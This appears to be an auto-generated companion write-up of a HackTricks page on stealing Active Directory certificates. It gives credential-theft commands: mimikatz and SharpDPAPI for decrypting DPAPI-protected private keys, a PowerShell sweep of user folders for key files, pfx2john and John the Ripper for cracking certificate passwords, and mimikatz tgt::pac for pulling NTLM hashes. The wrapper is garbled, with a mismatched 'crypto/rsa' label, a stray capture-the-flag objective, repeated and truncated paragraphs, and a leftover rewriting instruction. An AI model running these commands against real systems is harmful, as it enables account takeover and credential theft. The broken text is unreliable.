# AD CS Certificate Theft

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A89D99015064E851`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/ad-certificates/certificate-theft.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/ad-certificates/certificate-theft.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

Before checking how to steal the certificates here you have some info about how to find what the certificate is useful for:

## Concept

Before checking how to steal the certificates here you have some info about how to find what the certificate is useful for:

## Objective

Reproduce the documented solution for AD CS Certificate Theft and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- What can I do with a certificate
- User Certificate Theft via DPAPI – THEFT2
- User Certificate Theft via DPAPI – THEFT2 (command 2)
- Finding Certificate Files – THEFT4

## Tools

file, john, openssl

## Phases

### analysis: What can I do with a certificate

Before checking how to steal the certificates here you have some info about how to find what the certificate is useful for:

```bash
# Powershell
$CertPath = "C:\path\to\cert.pfx"
$CertPass = "P@ssw0rd"
$Cert = New-Object
System.Security.Cryptography.X509Certificates.X509Certificate2 @($CertPath, $CertPass)
$Cert.EnhancedKeyUsageList

# cmd
certutil.exe -dump -v cert.pfx
```

### analysis: User Certificate Theft via DPAPI – THEFT2

More info about DPAPI in: {% content-ref url="../../windows-local-privilege-escalation/dpapi-extracting-passwords.md" %} dpapi-extracting-passwords.md {% endcontent-ref %} In Windows, certificate private keys are safeguarded by DPAPI. It's crucial to recognize that the storage locations for user and machine private keys are distinct, and the file structures vary depending on the cryptographic API utilized by the operating system. SharpDPAPI is a tool that can navigate these differences automatic

```bash
# With mimikatz, when running in the user's context
dpapi::masterkey /in:"C:\PATH\TO\KEY" /rpc

# With mimikatz, if the user's password is known
dpapi::masterkey /in:"C:\PATH\TO\KEY" /sid:accountSid /password:PASS
```

### analysis: User Certificate Theft via DPAPI – THEFT2 (command 2)

More info about DPAPI in: {% content-ref url="../../windows-local-privilege-escalation/dpapi-extracting-passwords.md" %} dpapi-extracting-passwords.md {% endcontent-ref %} In Windows, certificate private keys are safeguarded by DPAPI. It's crucial to recognize that the storage locations for user and machine private keys are distinct, and the file structures vary depending on the cryptographic API utilized by the operating system. SharpDPAPI is a tool that can navigate these differences automatic

```bash
# Decrypting using SharpDPAPI
SharpDPAPI.exe certificates /mkfile:C:\temp\mkeys.txt

# Converting .pem to .pfx
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx
```

### analysis: Finding Certificate Files – THEFT4

Certificates are sometimes found directly within the filesystem, such as in file shares or the Downloads folder. The most commonly encountered types of certificate files targeted towards Windows environments are .pfx and .p12 files. Though less frequently, files with extensions .pkcs12 and .pem also appear. Additional noteworthy certificate-related file extensions include: .key for private keys, .crt/.cer for certificates only, .csr for Certificate Signing Requests, which do not contain certific

```bash
# Example command to search for certificate files in PowerShell
Get-ChildItem -Recurse -Path C:\Users\ -Include *.pfx, *.p12, *.pkcs12, *.pem, *.key, *.crt, *.cer, *.csr, *.jks, *.keystore, *.keys

# Example command to use pfx2john.py for extracting a hash from a PKCS#12 file
pfx2john.py certificate.pfx > hash.txt

# Command to crack the hash with JohnTheRipper
john --wordlist=passwords.txt hash.txt
```

### analysis: NTLM Credential Theft via PKINIT – THEFT5

The given content explains a method for NTLM credential theft via PKINIT, specifically through the theft method labeled as THEFT5. Here's a re-explanation in passive voice, with the content anonymized and summarized where applicable: To support NTLM authentication [MS-NLMP] for applications that do not facilitate Kerberos authentication, the KDC is designed to return the user's NTLM one-way function (OWF) within the privilege attribute certificate (PAC), specifically in the PAC_CREDENTIAL_INFO b

```bash
tgt::pac /caname:generic-DC-CA /subject:genericUser /castore:current_user /domain:domain.local
```

**Expected:** return the user's NTLM one-way function (OWF) within the privilege attribute certificate (PAC), specifically in the PAC_CREDENTIAL_INFO buffer, when PKCA is utilized.

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/ad-certificates/certificate-theft.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/ad-certificates/certificate-theft.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
